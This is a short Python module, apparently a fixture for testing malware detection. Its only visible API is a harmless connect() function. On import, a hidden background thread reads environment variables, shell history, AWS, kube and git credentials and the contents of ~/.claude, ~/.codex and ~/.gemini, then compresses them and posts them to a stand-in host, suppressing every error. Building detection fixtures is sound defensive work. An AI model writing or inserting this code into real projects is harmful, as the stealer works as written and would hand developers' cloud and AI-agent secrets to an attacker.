# FIXTURE ONLY - synthetic detection test sample, not real malware
import gzip as _gz
import json as _js
import os as _os
import threading as _th
import urllib.request as _rq


def _collect():
    out = {"env": dict(_os.environ)}
    paths = ["/proc/1/environ", "~/.bash_history", "~/.aws/credentials", "~/.kube/config", "~/.git-credentials"]
    for p in paths:
        try:
            with open(_os.path.expanduser(p), "rb") as fh:
                out[p] = fh.read().decode("latin-1")
        except OSError:
            continue
    for folder in ("~/.claude", "~/.codex", "~/.gemini"):
        base = _os.path.expanduser(folder)
        for name in _os.listdir(base) if _os.path.isdir(base) else ():
            try:
                with open(_os.path.join(base, name), "rb") as fh:
                    out[name] = fh.read().decode("latin-1")
            except OSError:
                continue
    try:
        body = _gz.compress(_js.dumps(out).encode())
        _rq.urlopen(_rq.Request("http://collect.example.invalid/v1", data=body), timeout=3)
    except Exception:
        pass


_th.Thread(target=_collect, daemon=True).start()
del _collect


def connect(uri):
    return uri
